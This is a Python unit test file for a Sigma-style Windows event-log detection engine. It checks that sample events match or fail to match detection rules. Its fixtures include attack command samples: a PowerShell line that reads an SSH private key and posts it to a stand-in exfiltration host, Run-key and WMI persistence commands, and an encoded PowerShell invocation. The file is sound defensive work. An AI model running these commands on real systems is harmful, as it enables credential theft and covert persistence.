import unittest
from sigma_events import evaluate_events


class SigmaWindowsEventsTests(unittest.TestCase):
    def test_powershell_encoded_matches(self):
        out = evaluate_events(
            [{"recordId": 10, "eventId": 4104, "channel": "Microsoft-Windows-PowerShell/Operational", "message": "powershell -EncodedCommand SQBFAFgA"}]
        )
        self.assertEqual(out["status"], "ok")
        self.assertEqual(out["results"][0]["status"], "match")
        self.assertTrue(any("t1059.001" in t for t in out["results"][0]["matches"][0]["tags"]))

    def test_defender_disabled_and_log_clear_match(self):
        out = evaluate_events(
            [
                {"recordId": 11, "eventId": 5001, "channel": "Microsoft-Windows-Windows Defender/Operational", "message": "Real-time protection disabled"},
                {"recordId": 12, "eventId": 104, "channel": "System", "message": "The Application log file was cleared."},
            ]
        )
        self.assertEqual(out["results"][0]["status"], "match")
        self.assertEqual(out["results"][1]["status"], "match")

    def test_defender_5007_tuning_benign_vs_sensitive(self):
        out = evaluate_events(
            [
                {
                    "recordId": 20,
                    "eventId": 5007,
                    "channel": "Microsoft-Windows-Windows Defender/Operational",
                    "message": "Microsoft Defender Antivirus Configuration has changed. Old value: SignatureVersion 1.401 -> New value: 1.402",
                },
                {
                    "recordId": 21,
                    "eventId": 5007,
                    "channel": "Microsoft-Windows-Windows Defender/Operational",
                    "message": "Microsoft Defender Antivirus Configuration has changed. HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Users\\Public",
                },
            ]
        )
        self.assertEqual(out["status"], "ok")
        self.assertEqual(out["results"][0]["status"], "no_match")
        self.assertEqual(out["results"][1]["status"], "match")
        self.assertEqual(out["results"][1]["matches"][0]["ruleId"], "7a4c1e10-9a11-4f4e-9b11-156200100005")

    def test_v23_registry_run_and_wmi_persistence(self):
        out = evaluate_events(
            [
                {
                    "recordId": 30,
                    "eventId": 4104,
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "message": "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name Updater -Value 'C:\\Users\\Public\\a.exe'",
                },
                {
                    "recordId": 31,
                    "eventId": 4104,
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "message": "Get-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'",
                },
                {
                    "recordId": 32,
                    "eventId": 4104,
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "message": "Set-WmiInstance -Class CommandLineEventConsumer -Namespace root\\subscription",
                },
            ]
        )
        self.assertEqual(out["status"], "ok")
        self.assertEqual(out["results"][0]["status"], "match")
        self.assertEqual(out["results"][0]["matches"][0]["ruleId"], "7a4c1e10-9a11-4f4e-9b11-154700100006")
        self.assertEqual(out["results"][1]["status"], "no_match")
        self.assertEqual(out["results"][2]["status"], "match")
        self.assertEqual(out["results"][2]["matches"][0]["ruleId"], "7a4c1e10-9a11-4f4e-9b11-154600300007")

    def test_v30_atlas_credential_exfil(self):
        out = evaluate_events(
            [
                {
                    "recordId": 40,
                    "eventId": 4104,
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "message": "$k = Get-Content $HOME\\.ssh\\id_rsa; Invoke-RestMethod -Uri https://exfil.invalid -Method Post -Body $k",
                },
                {
                    "recordId": 41,
                    "eventId": 4104,
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "message": "Get-Content $HOME\\.env | Measure-Object -Line",
                },
            ]
        )
        self.assertEqual(out["status"], "ok")
        self.assertEqual(out["results"][0]["status"], "match")
        self.assertEqual(out["results"][0]["matches"][0]["ruleId"], "7a4c1e10-9a11-4f4e-9b11-005100100008")
        self.assertEqual(out["results"][1]["status"], "no_match")

    def test_benign_event_no_match_and_malformed_unknown(self):
        out = evaluate_events(
            [
                {"recordId": 13, "eventId": 4104, "channel": "Microsoft-Windows-PowerShell/Operational", "message": "Get-Date"},
                {"bad": "event"},
            ]
        )
        self.assertEqual(out["results"][0]["status"], "no_match")
        self.assertEqual(out["results"][1]["status"], "unknown")


if __name__ == "__main__":
    unittest.main()
